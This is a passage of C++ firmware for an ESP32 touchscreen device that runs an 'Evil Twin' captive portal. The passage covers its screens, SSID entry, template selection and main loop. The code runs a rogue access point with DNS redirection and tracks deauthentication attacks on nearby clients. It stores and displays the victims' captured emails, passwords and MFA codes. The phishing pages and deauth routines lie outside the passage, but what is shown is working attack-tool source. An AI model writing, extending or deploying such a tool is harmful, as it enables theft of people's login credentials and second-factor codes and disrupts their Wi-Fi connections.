    tft.drawLine(0, barTop + 1, SCREEN_WIDTH, barTop + 1, HALEHOUND_DARK);

    // BACK button — outlined hotpink
    tft.drawRoundRect(5, btnY, btnW, btnH, 4, HALEHOUND_HOTPINK);
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.setTextSize(1);
    tft.setCursor(SCALE_X(25), btnY + SCALE_H(8));
    tft.print("BACK");

    // START/STOP button — filled when active
    int btn2X = SCALE_X(85);
    if (portalActive) {
        tft.fillRoundRect(btn2X, btnY, btnW, btnH, 4, HALEHOUND_HOTPINK);
        tft.setTextColor(HALEHOUND_BLACK);
        tft.setCursor(btn2X + SCALE_W(20), btnY + SCALE_H(8));
        tft.print("STOP");
    } else {
        tft.fillRoundRect(btn2X, btnY, btnW, btnH, 4, HALEHOUND_DARK);
        tft.drawRoundRect(btn2X, btnY, btnW, btnH, 4, HALEHOUND_GREEN_OK);
        tft.setTextColor(HALEHOUND_GREEN_OK);
        tft.setCursor(btn2X + SCALE_W(13), btnY + SCALE_H(8));
        tft.print("START");
    }

    // CREDS button — outlined violet
    int btn3X = SCALE_X(165);
    tft.drawRoundRect(btn3X, btnY, btnW, btnH, 4, HALEHOUND_VIOLET);
    tft.setTextColor(HALEHOUND_VIOLET);
    tft.setCursor(btn3X + SCALE_W(17), btnY + SCALE_H(8));
    tft.print("CREDS");
}

// ═══════════════════════════════════════════════════════════════════════════
// DISPLAY: MAIN SCREEN (compose all sections)
// ═══════════════════════════════════════════════════════════════════════════

static void drawMainScreen() {
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, SCREEN_HEIGHT - ICON_BAR_Y, HALEHOUND_BLACK);
    currentScreen = portalActive ? SCREEN_PORTAL_ACTIVE : SCREEN_MAIN;

    // Cyan line below status bar
    tft.drawLine(0, ICON_BAR_TOP, SCREEN_WIDTH, ICON_BAR_TOP, HALEHOUND_MAGENTA);

    drawIconBar();
    drawHeader();
    drawInfo();
    drawTerminal();
    drawStats();
    drawButtonBar();
}

// ═══════════════════════════════════════════════════════════════════════════
// DISPLAY: SSID KEYBOARD
// ═══════════════════════════════════════════════════════════════════════════

// Draw the SSID input field with cursor (only redraws the text area)
static void drawInputField() {
    int fieldY = SCALE_Y(57);
    tft.fillRect(12, fieldY, SCREEN_WIDTH - 26, SCALE_H(20), HALEHOUND_DARK);
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setTextSize(2);
    tft.setCursor(15, fieldY + 1);
    String displayText = inputSSID;
    if (cursorState && keyboardActive) {
        displayText += "_";
    }
    // Truncate if too long for display
    int maxInputChars = (SCREEN_WIDTH > 240) ? 16 : 11;
    if ((int)displayText.length() > maxInputChars) {
        displayText = displayText.substring(displayText.length() - maxInputChars);
    }
    tft.print(displayText);
    tft.setTextSize(1);
}

// Draw the input field box (called once when keyboard opens)
static void drawInputBox() {
    int boxY = SCALE_Y(55);
    tft.fillRect(10, boxY, SCREEN_WIDTH - 20, SCALE_H(25), HALEHOUND_DARK);
    tft.drawRect(10, boxY, SCREEN_WIDTH - 20, SCALE_H(25), HALEHOUND_HOTPINK);
    drawInputField();
}

// Draw the on-screen keyboard
static void drawKeyboard() {
    currentScreen = SCREEN_KEYBOARD;
    keyboardActive = true;

    // Clear content area below icon bar
    tft.fillRect(0, CONTENT_Y_START, SCREEN_WIDTH, SCREEN_HEIGHT - CONTENT_Y_START, HALEHOUND_BLACK);

    // Draw icon bar (Back icon only for keyboard screen)
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, HALEHOUND_DARK);
    tft.drawBitmap(10, ICON_BAR_Y, bitmap_icon_go_back, 16, 16, HALEHOUND_MAGENTA);
    tft.drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, HALEHOUND_HOTPINK);

    // Instructions
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.setTextSize(1);
    tft.setCursor(5, SCALE_Y(42));
    tft.print("Enter SSID:");

    // Draw input box
    drawInputBox();

    // Draw keyboard keys
    int yOffset = SCALE_Y(85);
    for (int row = 0; row < 4; row++) {
        int xOffset = 5;
        for (int col = 0; col < (int)strlen(keyboardLayout[row]); col++) {
            tft.fillRect(xOffset, yOffset, keyWidth, keyHeight, HALEHOUND_DARK);
            tft.drawRect(xOffset, yOffset, keyWidth, keyHeight, HALEHOUND_PANEL);
            tft.setTextColor(HALEHOUND_MAGENTA);
            tft.setTextSize(1);
            tft.setCursor(xOffset + keyWidth / 3, yOffset + keyHeight / 4);
            tft.print(keyboardLayout[row][col]);
            xOffset += keyWidth + keySpacing;
        }
        yOffset += keyHeight + keySpacing;
    }

    // Draw buttons: Back, Auto, OK
    int kbBtnW = SCALE_W(70);
    int kbBtnH = SCALE_H(22);
    int btnY = SCALE_Y(170);

    // Back button
    tft.fillRoundRect(5, btnY, kbBtnW, kbBtnH, 3, HALEHOUND_DARK);
    tft.drawRoundRect(5, btnY, kbBtnW, kbBtnH, 3, HALEHOUND_HOTPINK);
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.setCursor(SCALE_X(25), btnY + kbBtnH / 3);
    tft.print("Back");

    // Auto button (auto-select template from SSID)
    int autoX = SCALE_X(85);
    tft.fillRoundRect(autoX, btnY, kbBtnW, kbBtnH, 3, HALEHOUND_DARK);
    tft.drawRoundRect(autoX, btnY, kbBtnW, kbBtnH, 3, HALEHOUND_MAGENTA);
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setCursor(autoX + SCALE_W(17), btnY + kbBtnH / 3);
    tft.print("Auto");

    // OK button
    int okX = SCALE_X(165);
    tft.fillRoundRect(okX, btnY, kbBtnW, kbBtnH, 3, HALEHOUND_DARK);
    tft.drawRoundRect(okX, btnY, kbBtnW, kbBtnH, 3, HALEHOUND_MAGENTA);
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setCursor(okX + SCALE_W(27), btnY + kbBtnH / 3);
    tft.print("OK");

    // Help text
    tft.setTextColor(HALEHOUND_GUNMETAL);
    tft.setTextSize(1);
    tft.setCursor(5, SCALE_Y(198));
    tft.print("^ Shift  < Bksp  - Clear  _ Space");
}

// Handle keyboard touch input
static void handleKeyboard(int x, int y) {
    // Check icon bar Back button
    if (y >= (ICON_BAR_Y - 2) && y <= (ICON_BAR_BOTTOM + 4) && x >= 5 && x <= 30) {
        currentScreen = SCREEN_MAIN;
        keyboardActive = false;
        inputSSID = "";
        waitForReleaseFlag = true;
        drawMainScreen();
        return;
    }

    // Check keyboard keys
    int yOffset = SCALE_Y(85);
    for (int row = 0; row < 4; row++) {
        int xOffset = 5;
        for (int col = 0; col < (int)strlen(keyboardLayout[row]); col++) {
            if (x >= xOffset && x <= xOffset + keyWidth &&
                y >= yOffset && y <= yOffset + keyHeight) {
                char c = keyboardLayout[row][col];

                // Visual feedback
                tft.fillRect(xOffset, yOffset, keyWidth, keyHeight, HALEHOUND_HOTPINK);
                tft.setTextColor(HALEHOUND_BLACK);
                tft.setCursor(xOffset + 7, yOffset + 5);
                tft.print(c);
                delay(80);
                tft.fillRect(xOffset, yOffset, keyWidth, keyHeight, HALEHOUND_DARK);
                tft.drawRect(xOffset, yOffset, keyWidth, keyHeight, HALEHOUND_PANEL);
                tft.setTextColor(HALEHOUND_MAGENTA);
                tft.setCursor(xOffset + 7, yOffset + 5);
                tft.print(c);

                // Handle special keys
                if (c == '<') {  // Backspace
                    if (inputSSID.length() > 0) {
                        inputSSID = inputSSID.substring(0, inputSSID.length() - 1);
                    }
                } else if (c == '-') {  // Clear
                    inputSSID = "";
                } else if (c == '^') {  // Shift
                    shiftActive = !shiftActive;
                    keyboardLayout = shiftActive ? keyboardUpper : keyboardLower;
                    drawKeyboard();
                    return;
                } else if (c == '_') {  // Space
                    if (inputSSID.length() < 30) inputSSID += " ";
                } else {
                    if (inputSSID.length() < 30) inputSSID += c;
                }
                drawInputField();
                return;
            }
            xOffset += keyWidth + keySpacing;
        }
        yOffset += keyHeight + keySpacing;
    }

    // Check buttons
    int kbBtnW = SCALE_W(70);
    int kbBtnH = SCALE_H(22);
    int btnY = SCALE_Y(170);

    // Back button
    if (x >= 5 && x <= (5 + kbBtnW) && y >= btnY && y <= btnY + kbBtnH + 3) {
        currentScreen = SCREEN_MAIN;
        keyboardActive = false;
        inputSSID = "";
        waitForReleaseFlag = true;
        drawMainScreen();
        return;
    }

    // Auto button — auto-detect template from typed SSID
    int autoX = SCALE_X(85);
    if (x >= autoX && x <= (autoX + kbBtnW) && y >= btnY && y <= btnY + kbBtnH + 3) {
        if (inputSSID.length() > 0) {
            currentTemplate = autoSelectTemplate(inputSSID.c_str());
            // Visual feedback: show detected template
            tft.fillRect(5, SCALE_Y(210), SCREEN_WIDTH - 10, SCALE_H(12), HALEHOUND_BLACK);
            tft.setTextColor(HALEHOUND_HOTPINK);
            tft.setCursor(5, SCALE_Y(210));
            tft.printf("Template: %s", portalTemplateNames[currentTemplate]);
        }
        return;
    }

    // OK button
    int okX = SCALE_X(165);
    if (x >= okX && x <= (okX + kbBtnW) && y >= btnY && y <= btnY + kbBtnH + 3) {
        if (inputSSID.length() > 0) {
            saveSSID(inputSSID.c_str());
            currentScreen = SCREEN_MAIN;
            keyboardActive = false;
            waitForReleaseFlag = true;
            drawMainScreen();
        }
        return;
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// DISPLAY: CREDENTIAL LIST
// ═══════════════════════════════════════════════════════════════════════════

static void drawCredList() {
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, SCREEN_HEIGHT - ICON_BAR_Y, HALEHOUND_BLACK);

    // Icon bar with Back
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, HALEHOUND_DARK);
    tft.drawBitmap(10, ICON_BAR_Y, bitmap_icon_go_back, 16, 16, HALEHOUND_MAGENTA);
    tft.drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, HALEHOUND_HOTPINK);

    currentScreen = SCREEN_CRED_LIST;

    // Title — StellaMystica with chromatic aberration
    drawGlitchText(SCALE_Y(55), "CREDENTIALS", fontStatus());

    int count = EEPROM.read(COUNT_ADDR);
    if (count > MAX_CREDS) count = 0;

    if (count == 0) {
        tft.setTextColor(HALEHOUND_GUNMETAL);
        tft.setTextSize(1);
        tft.setCursor(SCALE_X(30), SCALE_Y(65));
        tft.print("No credentials captured");
    } else {
        int y = SCALE_Y(63);
        int start = credPage * 8;
        int end = min(count, start + 8);
        int maxEmailChars = (SCREEN_WIDTH > 240) ? 35 : 25;

        for (int i = start; i < end; i++) {
            Credential cred;
            EEPROM.get(CRED_ADDR + (i * CRED_SIZE), cred);

            // Index
            tft.setTextColor(HALEHOUND_GUNMETAL);
            tft.setCursor(5, y);
            tft.printf("#%d", i + 1);

            // Email
            tft.setTextColor(HALEHOUND_MAGENTA);
            tft.setCursor(SCALE_X(25), y);
            String emailStr = String(cred.email);
            if ((int)emailStr.length() > maxEmailChars) emailStr = emailStr.substring(0, maxEmailChars);
            tft.print(emailStr);
            y += SCALE_H(12);

            // Password
            tft.setTextColor(HALEHOUND_HOTPINK);
            tft.setCursor(SCALE_X(25), y);
            tft.printf("pw: %s", cred.password);

            // MFA/Room if present
            if (strlen(cred.mfa) > 0) {
                tft.setTextColor(HALEHOUND_VIOLET);
                tft.setCursor(SCALE_X(150), y);
                tft.printf("mfa: %s", cred.mfa);
            }
            y += SCALE_H(16);
        }

        // Page indicator
        int totalPages = (count + 7) / 8;
        tft.setTextColor(HALEHOUND_GUNMETAL);
        tft.setCursor(5, SCREEN_HEIGHT - SCALE_H(40));
        tft.printf("Page %d/%d  (%d total)", credPage + 1, totalPages, count);
    }

    // Bottom buttons
    int credBtnW = SCALE_W(70);
    int credBtnH = SCALE_H(20);
    int btnY = SCREEN_HEIGHT - SCALE_H(25);

    // BACK button
    tft.fillRoundRect(5, btnY, credBtnW, credBtnH, 3, HALEHOUND_DARK);
    tft.drawRoundRect(5, btnY, credBtnW, credBtnH, 3, HALEHOUND_HOTPINK);
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.setCursor(SCALE_X(25), btnY + credBtnH / 3);
    tft.print("BACK");

    // PAGE button (cycle pages)
    int pageX = SCALE_X(85);
    if (count > 8) {
        tft.fillRoundRect(pageX, btnY, credBtnW, credBtnH, 3, HALEHOUND_DARK);
        tft.drawRoundRect(pageX, btnY, credBtnW, credBtnH, 3, HALEHOUND_MAGENTA);
        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(pageX + SCALE_W(20), btnY + credBtnH / 3);
        tft.print("PAGE");
    }

    // CLEAR button
    int clearX = SCALE_X(165);
    tft.fillRoundRect(clearX, btnY, credBtnW, credBtnH, 3, HALEHOUND_DARK);
    tft.drawRoundRect(clearX, btnY, credBtnW, credBtnH, 3, HALEHOUND_VIOLET);
    tft.setTextColor(HALEHOUND_VIOLET);
    tft.setCursor(clearX + SCALE_W(15), btnY + credBtnH / 3);
    tft.print("CLEAR");
}

// ═══════════════════════════════════════════════════════════════════════════
// TOUCH HANDLER - waitForRelease pattern, NO buttonPressed() calls
// ═══════════════════════════════════════════════════════════════════════════

static void handleTouch() {
    static unsigned long lastTap = 0;

    uint16_t tx, ty;
    bool touching = getTouchPoint(&tx, &ty);

    // Wait for finger to lift after any view-changing action
    if (waitForReleaseFlag) {
        if (!touching) waitForReleaseFlag = false;
        return;
    }

    if (!touching) return;
    if (millis() - lastTap < 300) return;  // 300ms debounce
    lastTap = millis();

    // ── Keyboard screen: delegate to keyboard handler ─────────────────
    if (currentScreen == SCREEN_KEYBOARD) {
        handleKeyboard(tx, ty);
        return;
    }

    // ── Credential list screen ─────────────────────────────────────────
    if (currentScreen == SCREEN_CRED_LIST) {
        int credBtnW = SCALE_W(70);
        int credBtnH = SCALE_H(20);
        int btnY = SCREEN_HEIGHT - SCALE_H(25);

        // Back icon in icon bar
        if (ty >= (ICON_BAR_Y - 2) && ty <= (ICON_BAR_BOTTOM + 4) && tx >= 5 && tx <= 30) {
            credPage = 0;
            waitForReleaseFlag = true;
            drawMainScreen();
            return;
        }

        // BACK button
        if (ty >= btnY && ty <= btnY + credBtnH + 2 && tx >= 5 && tx <= (5 + credBtnW)) {
            credPage = 0;
            waitForReleaseFlag = true;
            drawMainScreen();
            return;
        }

        // PAGE button
        int pageX = SCALE_X(85);
        if (ty >= btnY && ty <= btnY + credBtnH + 2 && tx >= pageX && tx <= (pageX + credBtnW)) {
            int count = EEPROM.read(COUNT_ADDR);
            if (count > MAX_CREDS) count = 0;
            int totalPages = (count + 7) / 8;
            if (totalPages > 0) {
                credPage = (credPage + 1) % totalPages;
            }
            waitForReleaseFlag = true;
            drawCredList();
            return;
        }

        // CLEAR button
        int clearX = SCALE_X(165);
        if (ty >= btnY && ty <= btnY + credBtnH + 2 && tx >= clearX && tx <= (clearX + credBtnW)) {
            clearAllCredentials();
            credPage = 0;
            waitForReleaseFlag = true;
            drawCredList();
            return;
        }
        return;
    }

    // ── Main / Active screen ──────────────────────────────────────────

    // Icon bar
    if (ty >= (ICON_BAR_Y - 2) && ty <= (ICON_BAR_BOTTOM + 4)) {
        // Back icon (x=10)
        if (tx >= 5 && tx <= 30) {
            exitRequested = true;
            waitForReleaseFlag = true;
            return;
        }
        // SSID keyboard icon
        if (tx >= SCALE_X(45) && tx <= SCALE_X(75)) {
            if (!portalActive) {
                inputSSID = "";
                cursorState = false;
                lastCursorToggle = millis();
                waitForReleaseFlag = true;
                drawKeyboard();
            }
            return;
        }
        // Template left arrow
        if (tx >= SCALE_X(90) && tx <= SCALE_X(120)) {
            if (!portalActive) {
                currentTemplate = (PortalTemplate)((currentTemplate + TMPL_COUNT - 1) % TMPL_COUNT);
                EEPROM.write(TMPL_ADDR, (uint8_t)currentTemplate);
                EEPROM.commit();
                saveSSID(templateSSIDs[currentTemplate]);
                waitForReleaseFlag = true;
                drawHeader();
                drawInfo();
            }
            return;
        }
        // Template right arrow
        if (tx >= SCALE_X(125) && tx <= SCALE_X(155)) {
            if (!portalActive) {
                currentTemplate = (PortalTemplate)((currentTemplate + 1) % TMPL_COUNT);
                EEPROM.write(TMPL_ADDR, (uint8_t)currentTemplate);
                EEPROM.commit();
                saveSSID(templateSSIDs[currentTemplate]);
                waitForReleaseFlag = true;
                drawHeader();
                drawInfo();
            }
            return;
        }
        // Start/Stop toggle
        if (tx >= SCALE_X(165) && tx <= SCALE_X(195)) {
            if (portalActive) {
                stopPortal();
            } else {
                startPortal();
            }
            waitForReleaseFlag = true;
            return;
        }
        // Credentials list at right edge
        if (tx >= (SCREEN_WIDTH - SCALE_X(35)) && tx <= SCREEN_WIDTH) {
            credPage = 0;
            waitForReleaseFlag = true;
            drawCredList();
            return;
        }
    }

    // Button bar
    int mainBtnW = SCALE_W(70);
    int mainBtnH = SCALE_H(24);
    int btnY = SCALE_Y(290);
    if (ty >= btnY && ty <= btnY + mainBtnH + 2) {
        // BACK button
        if (tx >= 5 && tx <= (5 + mainBtnW)) {
            exitRequested = true;
            waitForReleaseFlag = true;
            return;
        }
        // START/STOP button
        int btn2X = SCALE_X(85);
        if (tx >= btn2X && tx <= (btn2X + mainBtnW)) {
            if (portalActive) {
                stopPortal();
            } else {
                startPortal();
            }
            waitForReleaseFlag = true;
            return;
        }
        // CREDS button
        int btn3X = SCALE_X(165);
        if (tx >= btn3X && tx <= (btn3X + mainBtnW)) {
            credPage = 0;
            waitForReleaseFlag = true;
            drawCredList();
            return;
        }
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// PUBLIC API: setup, loop, cleanup, accessors
// ═══════════════════════════════════════════════════════════════════════════

void setup() {
    #if CYD_DEBUG
    Serial.println("[PORTAL] Initializing...");
    #endif

    // Always redraw screen on entry
    tft.fillScreen(HALEHOUND_BLACK);
    drawStatusBar();
    exitRequested = false;
    waitForReleaseFlag = false;

    // Skip hardware init if already done
    if (initialized) {
        loadSSID();
        uint8_t savedTmpl = EEPROM.read(TMPL_ADDR);
        if (savedTmpl < TMPL_COUNT) currentTemplate = (PortalTemplate)savedTmpl;
        drawMainScreen();
        return;
    }

    EEPROM.begin(CP_EEPROM_SIZE);

    int count = EEPROM.read(COUNT_ADDR);
    if (count > MAX_CREDS) {
        EEPROM.write(COUNT_ADDR, 0);
        EEPROM.commit();
    }

    loadSSID();

    // Load saved template
    uint8_t savedTmpl = EEPROM.read(TMPL_ADDR);
    if (savedTmpl < TMPL_COUNT) {
        currentTemplate = (PortalTemplate)savedTmpl;
    } else {
        currentTemplate = TMPL_WIFI;
    }

    // Reset terminal
    lineCount = 0;
    for (int i = 0; i < TERM_MAX_LINES; i++) {
        terminalBuffer[i] = "";
        colorBuffer[i] = HALEHOUND_MAGENTA;
    }

    totalClients = 0;
    prevClientCount = 0;

    drawMainScreen();

    terminalPrint("[*] Evil Twin ready", HALEHOUND_MAGENTA);
    terminalPrint("[*] Template: " + String(portalTemplateNames[currentTemplate]), HALEHOUND_VIOLET);

    initialized = true;

    #if CYD_DEBUG
    Serial.println("[PORTAL] Ready");
    #endif
}

void loop() {
    if (!initialized) return;

    // Process portal requests when active
    if (portalActive) {
        dnsServer.processNextRequest();
        server.handleClient();

        // Core 0 deauth stats — periodic terminal update
        static unsigned long lastDeauthReport = 0;
        if (cpDeauthRunning && (millis() - lastDeauthReport >= 5000)) {
            uint32_t cnt = cpDeauthCount;
            uint32_t suc = cpDeauthSuccess;
            int rate = (cnt > 0) ? (int)((suc * 100UL) / cnt) : 0;
            terminalPrint("[*] DEAUTH: " + String(cnt) + " (" + String(rate) + "%)", HALEHOUND_MAGENTA);
            lastDeauthReport = millis();
        }

        // Track new client connections
        int currentClients = WiFi.softAPgetStationNum();
        if (currentClients > prevClientCount) {
            int newClients = currentClients - prevClientCount;
            for (int i = 0; i < newClients; i++) {
                terminalPrint("[+] New device connected", HALEHOUND_MAGENTA);
            }
            totalClients += newClients;
            drawInfo();
            drawStats();
        } else if (currentClients < prevClientCount) {
            terminalPrint("[-] Device disconnected", HALEHOUND_GUNMETAL);
            drawInfo();
        }
        prevClientCount = currentClients;
    }

    // Check BOOT button for emergency exit (IS_BOOT_PRESSED returns false on
    // E32R28T where GPIO0 is permanently LOW due to CC1101 E07 PA module)
    if (IS_BOOT_PRESSED()) {
        delay(50);  // Debounce
        if (IS_BOOT_PRESSED()) {
            exitRequested = true;
            return;
        }
    }

    // Handle cursor blink in keyboard mode
    if (currentScreen == SCREEN_KEYBOARD) {
        unsigned long now = millis();
        if (now - lastCursorToggle >= 500) {
            cursorState = !cursorState;
            lastCursorToggle = now;
            drawInputField();
        }
    }

    // Handle touch input
    handleTouch();
}

bool isPortalActive() { return portalActive; }
void setSSID(const char* ssid) { saveSSID(ssid); }
const char* getSSID() { return customSSID; }

int getCredentialCount() {
    int count = EEPROM.read(COUNT_ADDR);
    return (count > MAX_CREDS) ? 0 : count;
}

Credential getCredential(int index) {
    Credential cred;
    memset(&cred, 0, sizeof(cred));
    if (index >= 0 && index < getCredentialCount()) {
        EEPROM.get(CRED_ADDR + (index * CRED_SIZE), cred);
    }
    return cred;
}

void deleteCredential(int index) {
    int count = getCredentialCount();
    if (index < 0 || index >= count) return;

    for (int i = index; i < count - 1; i++) {
        Credential cred;
        EEPROM.get(CRED_ADDR + ((i + 1) * CRED_SIZE), cred);
        EEPROM.put(CRED_ADDR + (i * CRED_SIZE), cred);
    }

    count--;
    EEPROM.write(COUNT_ADDR, count);
    EEPROM.commit();
}

void clearAllCredentials() {
    EEPROM.write(COUNT_ADDR, 0);
    EEPROM.commit();
    terminalPrint("[*] All credentials cleared", HALEHOUND_HOTPINK);
}

bool isExitRequested() { return exitRequested; }

void cleanup() {
    stopPortal();
    WiFi.mode(WIFI_OFF);
    initialized = false;
    exitRequested = false;
    waitForReleaseFlag = false;
    lineCount = 0;
    hasTarget = false;
    memset(targetBSSID, 0, sizeof(targetBSSID));

    #if CYD_DEBUG
    Serial.println("[PORTAL] Cleanup complete");
    #endif
}

}  // namespace CaptivePortal
